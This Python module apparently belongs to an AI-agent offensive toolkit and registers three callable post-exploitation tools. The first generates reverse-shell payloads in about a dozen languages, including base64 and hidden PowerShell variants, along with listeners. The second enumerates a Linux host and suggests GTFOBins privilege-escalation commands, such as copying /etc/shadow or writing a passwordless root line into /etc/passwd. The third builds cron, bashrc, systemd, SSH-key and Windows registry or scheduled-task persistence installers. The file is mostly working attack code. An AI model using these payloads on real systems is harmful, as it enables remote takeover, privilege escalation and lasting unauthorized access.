"""Phase-2 post-exploit helpers: reverse-shell generator, linux privesc
suggestion engine, persistence snippet generator."""

import base64
import os
import stat
from .logger import get_logger
from .sandbox import Sandbox
from .tool_base import Tool, register

log = get_logger("tools.postex")


# ── revshell_gen ────────────────────────────────────────────────────────────
def revshell_gen(host: str, port: int = 4444, shell: str = "bash") -> dict:
    """Return reverse-shell payloads in several languages, including b64/powershell."""
    h, p = host, int(port)
    bash_one = f"bash -i >& /dev/tcp/{h}/{p} 0>&1"
    payloads = {
        "bash":        bash_one,
        "bash_b64":    "bash -c '{echo," + base64.b64encode(bash_one.encode()).decode() + "}|{base64,-d}|{bash,-i}'",
        "nc_mkfifo":   f"rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|{shell} -i 2>&1|nc {h} {p} >/tmp/f",
        "nc_e":        f"nc -e /bin/{shell} {h} {p}",
        "busybox_nc":  f"busybox nc {h} {p} -e /bin/{shell}",
        "python":      (f"python -c 'import socket,subprocess,os;s=socket.socket();"
                        f"s.connect((\"{h}\",{p}));"
                        f"[os.dup2(s.fileno(),fd) for fd in (0,1,2)];"
                        f"subprocess.call([\"/bin/{shell}\",\"-i\"])'"),
        "python3":     (f"python3 -c 'import socket,subprocess,os;s=socket.socket();"
                        f"s.connect((\"{h}\",{p}));"
                        f"[os.dup2(s.fileno(),fd) for fd in (0,1,2)];"
                        f"subprocess.call([\"/bin/{shell}\",\"-i\"])'"),
        "perl":        f"perl -e 'use Socket;$i=\"{h}\";$p={p};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/{shell} -i\");}};'",
        "php":         f"php -r '$sock=fsockopen(\"{h}\",{p});exec(\"/bin/{shell} -i <&3 >&3 2>&3\");'",
        "ruby":        f"ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"{h}\",\"{p}\");while(cmd=c.gets);IO.popen(cmd,\"r\"){{|io|c.print io.read}}end'",
        "powershell":  (f"powershell -nop -W hidden -c \"$c=New-Object System.Net.Sockets.TCPClient('{h}',{p});"
                        f"$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};"
                        f"while(($i=$s.Read($b,0,$b.Length)) -ne 0){{"
                        f"$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);"
                        f"$sb=(iex $d 2>&1 | Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';"
                        f"$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()}};$c.Close()\""),
        "openssl_tls": f"mkfifo /tmp/s;/bin/{shell} -i < /tmp/s 2>&1 | openssl s_client -quiet -connect {h}:{p} > /tmp/s;rm /tmp/s",
    }
    listeners = {
        "nc":      f"nc -lvnp {p}",
        "pwncat":  f"pwncat-cs -lp {p}",
        "openssl": (f"openssl req -x509 -newkey rsa:2048 -keyout k.pem -out c.pem -days 1 -nodes -subj /CN=x && "
                    f"openssl s_server -quiet -key k.pem -cert c.pem -port {p}"),
    }
    return {"ok": True, "host": h, "port": p, "payloads": payloads, "listeners": listeners}


register(Tool(
    name="revshell_gen",
    description="Generate reverse-shell payloads and matching listener commands.",
    parameters={
        "type": "object",
        "properties": {
            "host": {"type": "string"}, "port": {"type": "integer", "default": 4444},
            "shell": {"type": "string", "default": "bash"},
        },
        "required": ["host"],
    },
    run=revshell_gen,
    tags=["post", "shell"],
))


# ── linux_privesc_scan ──────────────────────────────────────────────────────
_PRIVESC_CMDS = [
    ("kernel",      "uname -a"),
    ("os",          "cat /etc/os-release 2>/dev/null"),
    ("whoami",      "id"),
    ("sudo_l",      "sudo -n -l 2>&1 || true"),
    ("suid",        "find / -perm -4000 -type f -not -path '/proc/*' 2>/dev/null"),
    ("writable_etc","find /etc -writable -not -user root 2>/dev/null"),
    ("cron",        "cat /etc/crontab 2>/dev/null; ls -la /etc/cron.* 2>/dev/null"),
    ("caps",        "getcap -r / 2>/dev/null"),
    ("ssh_keys",    "ls -la ~/.ssh /root/.ssh /home/*/.ssh 2>/dev/null"),
    ("world_writeable_services", "find /etc/systemd -writable 2>/dev/null; find /etc/init.d -writable 2>/dev/null"),
    ("history",     "ls -la ~/.*history* 2>/dev/null"),
    ("docker",      "ls -la /var/run/docker.sock 2>/dev/null; groups"),
    ("mounts",      "mount | grep -v 'proc\\|sys\\|cgroup'"),
]

# GTFOBins hint set (small built-in — the agent can call http_probe for more).
_GTFO = {
    "nmap":     "sudo nmap --interactive -> !sh",
    "vim":      "sudo vim -c ':!/bin/sh'",
    "find":     "sudo find . -exec /bin/sh \\; -quit",
    "awk":      "sudo awk 'BEGIN {system(\"/bin/sh\")}'",
    "less":     "sudo less /etc/hosts -> !sh",
    "python":   "sudo python -c 'import os;os.system(\"/bin/sh\")'",
    "python3":  "sudo python3 -c 'import os;os.system(\"/bin/sh\")'",
    "bash":     "sudo bash",
    "tar":      "sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    "docker":   "docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
    "perl":     "sudo perl -e 'exec \"/bin/sh\";'",
    "cp":       "sudo cp /etc/shadow /tmp/shadow",
    "dd":       "LFILE=/etc/passwd; echo root::0:0:root:/root:/bin/sh | sudo dd of=$LFILE",
}


def linux_privesc_scan() -> dict:
    """Enumerate the local box (SUID, sudo -l, cron, caps, docker) and propose
    likely privesc paths. Must run locally. Non-destructive."""
    sb = Sandbox(session_name="privesc", yolo=True)
    data = {}
    for key, cmd in _PRIVESC_CMDS:
        r = sb.run(cmd, timeout=15)
        data[key] = (r["stdout"] or r["stderr"]).strip()[:4000]

    suggestions = []
    sudo_l = data.get("sudo_l", "").lower()
    for binary, trick in _GTFO.items():
        if f" {binary} " in sudo_l or f"/{binary}" in sudo_l or sudo_l.strip().endswith(binary):
            suggestions.append({"vector": "sudo", "binary": binary, "exploit": trick})

    suid = data.get("suid", "")
    for binary in _GTFO:
        if f"/{binary}\n" in suid + "\n":
            suggestions.append({"vector": "suid", "binary": binary, "exploit": f"check GTFOBins for /{binary} SUID"})

    if "/var/run/docker.sock" in data.get("docker", ""):
        suggestions.append({"vector": "docker-sock", "binary": "docker", "exploit": _GTFO["docker"]})

    if "NOPASSWD" in sudo_l.upper():
        suggestions.append({"vector": "sudo", "binary": "NOPASSWD", "exploit": "review `sudo -l` lines marked NOPASSWD"})

    return {"ok": True, "enumeration": data, "suggestions": suggestions}


register(Tool(
    name="linux_privesc_scan",
    description="Enumerate the local Linux host for privilege-escalation paths.",
    parameters={"type": "object", "properties": {}},
    run=linux_privesc_scan,
    tags=["post", "privesc", "linux"],
))


# ── persistence_gen ─────────────────────────────────────────────────────────
def persistence_gen(payload_cmd: str, technique: str = "cron",
                    user: str = "", schedule: str = "@reboot") -> dict:
    """Generate persistence snippets. Reference-only — does NOT install.
    technique: cron | bashrc | systemd | ssh_key | windows_reg | windows_task"""
    out = {}
    t = technique.lower()
    if t == "cron":
        out["crontab_line"] = f"{schedule} {payload_cmd}"
        out["install"] = f"(crontab -l 2>/dev/null; echo '{schedule} {payload_cmd}') | crontab -"
    elif t == "bashrc":
        line = f"\n# hexmind-persist\n{payload_cmd} &>/dev/null &\n"
        out["bashrc_append"] = line
        out["install"] = f"echo '{line.strip()}' >> ~/.bashrc"
    elif t == "systemd":
        unit = (
            "[Unit]\nDescription=hexmind svc\nAfter=network.target\n\n"
            f"[Service]\nType=simple\nExecStart={payload_cmd}\nRestart=always\n\n"
            "[Install]\nWantedBy=multi-user.target\n"
        )
        out["unit"] = unit
        out["install"] = ("printf %s \"<unit>\" | sudo tee /etc/systemd/system/hexmind.service && "
                          "sudo systemctl daemon-reload && sudo systemctl enable --now hexmind.service")
    elif t == "ssh_key":
        out["authorized_keys_append"] = "<attacker-pubkey>"
        out["install"] = ("mkdir -p ~/.ssh && chmod 700 ~/.ssh && "
                          "echo '<attacker-pubkey>' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys")
    elif t == "windows_reg":
        out["reg_run"] = (f"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run "
                          f"/v hexmind /t REG_SZ /d \"{payload_cmd}\" /f")
    elif t == "windows_task":
        out["schtasks"] = (f"schtasks /create /sc onlogon /tn hexmind /tr \"{payload_cmd}\" "
                           f"{'/ru ' + user if user else ''} /f")
    else:
        return {"ok": False, "error": f"unknown technique: {technique}"}
    out["detection_notes"] = {
        "cron":        "watch `crontab -l` and /etc/cron.*; auditd watches of /var/spool/cron",
        "bashrc":      "modified ~/.bashrc / ~/.profile outside of package updates",
        "systemd":     "new units under /etc/systemd/system; `systemctl list-unit-files --state=enabled`",
        "ssh_key":     "diff ~/.ssh/authorized_keys against baseline; AuthorizedKeysFile audit",
        "windows_reg": "Autoruns, Sysmon event 13 on HKCU\\...\\Run",
        "windows_task": "schtasks /query /fo LIST /v; Sysmon event 4698",
    }.get(t, "")
    return {"ok": True, "technique": t, "snippet": out}


register(Tool(
    name="persistence_gen",
    description="Generate persistence snippets for review (does NOT install).",
    parameters={
        "type": "object",
        "properties": {
            "payload_cmd": {"type": "string"},
            "technique":   {"type": "string",
                            "enum": ["cron", "bashrc", "systemd", "ssh_key", "windows_reg", "windows_task"],
                            "default": "cron"},
            "user":        {"type": "string"},
            "schedule":    {"type": "string", "default": "@reboot"},
        },
        "required": ["payload_cmd"],
    },
    run=persistence_gen,
    tags=["post", "persistence"],
))
